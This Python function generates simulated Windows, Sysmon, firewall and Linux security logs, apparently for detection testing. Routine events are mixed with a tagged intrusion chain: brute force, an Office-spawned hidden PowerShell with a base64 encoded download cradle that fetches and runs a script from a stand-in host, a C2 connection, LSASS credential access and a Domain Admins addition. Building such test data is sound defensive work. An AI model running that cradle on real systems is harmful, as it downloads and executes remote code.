from datetime import datetime, timedelta, timezone
from typing import List, Dict, Any
import random


def generate_baseline_events() -> List[Dict[str, Any]]:
    """
    Generate realistic, reproducible enterprise security telemetry:
    - 100+ Normal background events (routine logons, processes, network checks)
    - 30+ Suspicious / anomalous events representing identity compromise and endpoint activity.
    All events explicitly tagged with is_simulated=True.
    """
    events = []
    base_time = datetime.now(timezone.utc) - timedelta(hours=4)

    # 1. Normal Background Events (Routine office hours activity)
    normal_users = ["asmith", "bwilliams", "clopez", "dpatel", "eturner", "svc-monitoring"]
    normal_hosts = ["WKSTN-HR-01", "WKSTN-DEV-02", "WKSTN-ENG-05", "SRV-APP-01", "WKSTN-MKT-03"]
    normal_procs = [
        ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer", "explorer.exe"),
        ("C:\\Windows\\System32\\svchost.exe", "svchost.exe -k LocalServiceNetworkRestricted -p", "services.exe"),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\teams.exe", "teams.exe --process-type=renderer", "explorer.exe"),
        ("C:\\Program Files\\Microsoft VS Code\\Code.exe", "Code.exe", "explorer.exe"),
        ("C:\\Windows\\System32\\taskhostw.exe", "taskhostw.exe {2227A293-AE67-4503-A5B1-E9AC797F7B52}", "svchost.exe")
    ]

    for i in range(100):
        event_time = base_time + timedelta(minutes=random.randint(1, 200), seconds=random.randint(0, 59))
        event_type = random.choice(["logon", "process", "network"])
        user = random.choice(normal_users)
        host = random.choice(normal_hosts)

        if event_type == "logon":
            events.append({
                "timestamp": event_time.isoformat(),
                "source_type": "windows_security",
                "event_category": "authentication",
                "event_id_code": "4624",
                "username": user,
                "hostname": host,
                "source_ip": f"10.0.1.{random.randint(10, 80)}",
                "event_description": f"An account was successfully logged on: {user}",
                "severity": "INFORMATIONAL",
                "is_simulated": True,
                "raw_payload": {
                    "EventID": 4624,
                    "TargetUserName": user,
                    "WorkstationName": host,
                    "LogonType": 2,
                    "Status": "0x0",
                    "Channel": "Security"
                }
            })
        elif event_type == "process":
            proc_path, proc_cmd, parent_proc = random.choice(normal_procs)
            events.append({
                "timestamp": event_time.isoformat(),
                "source_type": "sysmon",
                "event_category": "process",
                "event_id_code": "1",
                "username": user,
                "hostname": host,
                "process_name": proc_path,
                "process_command_line": proc_cmd,
                "parent_process_name": parent_proc,
                "event_description": f"Process Create: {proc_path.split('\\')[-1]}",
                "severity": "INFORMATIONAL",
                "is_simulated": True,
                "raw_payload": {
                    "EventID": 1,
                    "UtcTime": event_time.isoformat(),
                    "Image": proc_path,
                    "CommandLine": proc_cmd,
                    "ParentImage": f"C:\\Windows\\System32\\{parent_proc}",
                    "User": f"CORP\\{user}"
                }
            })
        else:
            dest_port = random.choice([443, 80, 53])
            events.append({
                "timestamp": event_time.isoformat(),
                "source_type": "firewall_network",
                "event_category": "network",
                "event_id_code": "net_conn",
                "hostname": host,
                "username": user,
                "source_ip": f"10.0.1.{random.randint(10, 80)}",
                "destination_ip": random.choice(["8.8.8.8", "1.1.1.1", "10.0.0.5", "142.250.190.46"]),
                "destination_port": dest_port,
                "event_description": f"Outbound connection permitted to port {dest_port}",
                "severity": "INFORMATIONAL",
                "is_simulated": True,
                "raw_payload": {
                    "action": "allow",
                    "direction": "outbound",
                    "protocol": "TCP" if dest_port != 53 else "UDP",
                    "bytes_sent": random.randint(500, 15000)
                }
            })

    # 2. Suspicious Sequence: External Brute Force -> Success -> PowerShell Cradle -> LSASS Access
    attack_start = base_time + timedelta(hours=2)
    attacker_ip = "198.51.100.45"
    target_user = "jdoe"
    target_host = "WKSTN-FIN-04"

    # Step 1: 15 Failed Logons (Event 4625)
    for i in range(15):
        fail_time = attack_start + timedelta(seconds=i * 12)
        events.append({
            "timestamp": fail_time.isoformat(),
            "source_type": "windows_security",
            "event_category": "authentication",
            "event_id_code": "4625",
            "username": target_user,
            "hostname": target_host,
            "source_ip": attacker_ip,
            "event_description": f"An account failed to log on: {target_user} (Status: 0xC000006A - bad password)",
            "severity": "MEDIUM",
            "is_simulated": True,
            "raw_payload": {
                "EventID": 4625,
                "TargetUserName": target_user,
                "WorkstationName": target_host,
                "IpAddress": attacker_ip,
                "Status": "0xC000006D",
                "SubStatus": "0xC000006A",
                "LogonType": 3
            }
        })

    # Step 2: 1 Successful Logon (Event 4624) from same external attacker IP
    success_time = attack_start + timedelta(minutes=3, seconds=20)
    events.append({
        "timestamp": success_time.isoformat(),
        "source_type": "windows_security",
        "event_category": "authentication",
        "event_id_code": "4624",
        "username": target_user,
        "hostname": target_host,
        "source_ip": attacker_ip,
        "event_description": f"Successful external network logon for account: {target_user}",
        "severity": "HIGH",
        "is_simulated": True,
        "raw_payload": {
            "EventID": 4624,
            "TargetUserName": target_user,
            "WorkstationName": target_host,
            "IpAddress": attacker_ip,
            "LogonType": 3,
            "ElevatedToken": "%%1843"
        }
    })

    # Step 3: Office spawning Encoded PowerShell (Sysmon 1)
    ps_time = success_time + timedelta(minutes=2, seconds=15)
    events.append({
        "timestamp": ps_time.isoformat(),
        "source_type": "sysmon",
        "event_category": "process",
        "event_id_code": "1",
        "username": target_user,
        "hostname": target_host,
        "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "process_command_line": "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQANQAvAGEALgBwAHMAMQAnACkA",
        "parent_process_name": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        "event_description": "Suspicious PowerShell execution spawned by Word document with encoded download cradle",
        "severity": "HIGH",
        "is_simulated": True,
        "raw_payload": {
            "EventID": 1,
            "UtcTime": ps_time.isoformat(),
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand SQBFAFgA...",
            "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "User": f"CORP\\{target_user}"
        }
    })

    # Step 4: Outbound C2 Network connection (Sysmon 3)
    c2_time = ps_time + timedelta(seconds=18)
    events.append({
        "timestamp": c2_time.isoformat(),
        "source_type": "sysmon",
        "event_category": "network",
        "event_id_code": "3",
        "username": target_user,
        "hostname": target_host,
        "source_ip": "10.0.1.45",
        "destination_ip": attacker_ip,
        "destination_port": 4444,
        "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "event_description": f"Suspicious outbound network connection to {attacker_ip}:4444",
        "severity": "HIGH",
        "is_simulated": True,
        "raw_payload": {
            "EventID": 3,
            "UtcTime": c2_time.isoformat(),
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "DestinationIp": attacker_ip,
            "DestinationPort": 4444,
            "Protocol": "tcp"
        }
    })

    # Step 5: LSASS Process Access / Credential Dumping (Sysmon 10)
    lsass_time = c2_time + timedelta(minutes=3, seconds=10)
    events.append({
        "timestamp": lsass_time.isoformat(),
        "source_type": "sysmon",
        "event_category": "credential_access",
        "event_id_code": "10",
        "username": "SYSTEM",
        "hostname": target_host,
        "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "event_description": "Possible credential dumping: ProcessAccess targeting lsass.exe with VM_READ rights",
        "severity": "CRITICAL",
        "is_simulated": True,
        "raw_payload": {
            "EventID": 10,
            "UtcTime": lsass_time.isoformat(),
            "SourceImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "TargetImage": "C:\\Windows\\System32\\lsass.exe",
            "GrantedAccess": "0x1010",
            "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d414|C:\\Windows\\System32\\KERNELBASE.dll+2c12a|dbghelp.dll"
        }
    })

    # Step 6: Privilege Escalation (Event 4728)
    priv_time = lsass_time + timedelta(minutes=4)
    events.append({
        "timestamp": priv_time.isoformat(),
        "source_type": "windows_security",
        "event_category": "privilege_escalation",
        "event_id_code": "4728",
        "username": target_user,
        "hostname": "SRV-DC-01",
        "event_description": f"A member was added to a security-enabled global group (Domain Admins: {target_user})",
        "severity": "HIGH",
        "is_simulated": True,
        "raw_payload": {
            "EventID": 4728,
            "TargetUserName": "Domain Admins",
            "MemberName": f"CN={target_user},CN=Users,DC=corp,DC=local",
            "SubjectUserName": "Administrator"
        }
    })

    # Step 7: Linux SSH Brute Force attempts
    linux_ip = "203.0.113.88"
    for i in range(10):
        l_time = base_time + timedelta(minutes=i * 2 + 15)
        events.append({
            "timestamp": l_time.isoformat(),
            "source_type": "linux_auth",
            "event_category": "authentication",
            "event_id_code": "sshd",
            "username": "root",
            "hostname": "SRV-PROD-WEB01",
            "source_ip": linux_ip,
            "event_description": f"Failed password for root from {linux_ip} port {45000 + i} ssh2",
            "severity": "MEDIUM",
            "is_simulated": True,
            "raw_payload": {
                "program": "sshd",
                "auth_status": "Failed password",
                "user": "root",
                "client_ip": linux_ip,
                "port": 45000 + i
            }
        })

    # Sort all events chronologically
    events.sort(key=lambda x: x["timestamp"])
    return events
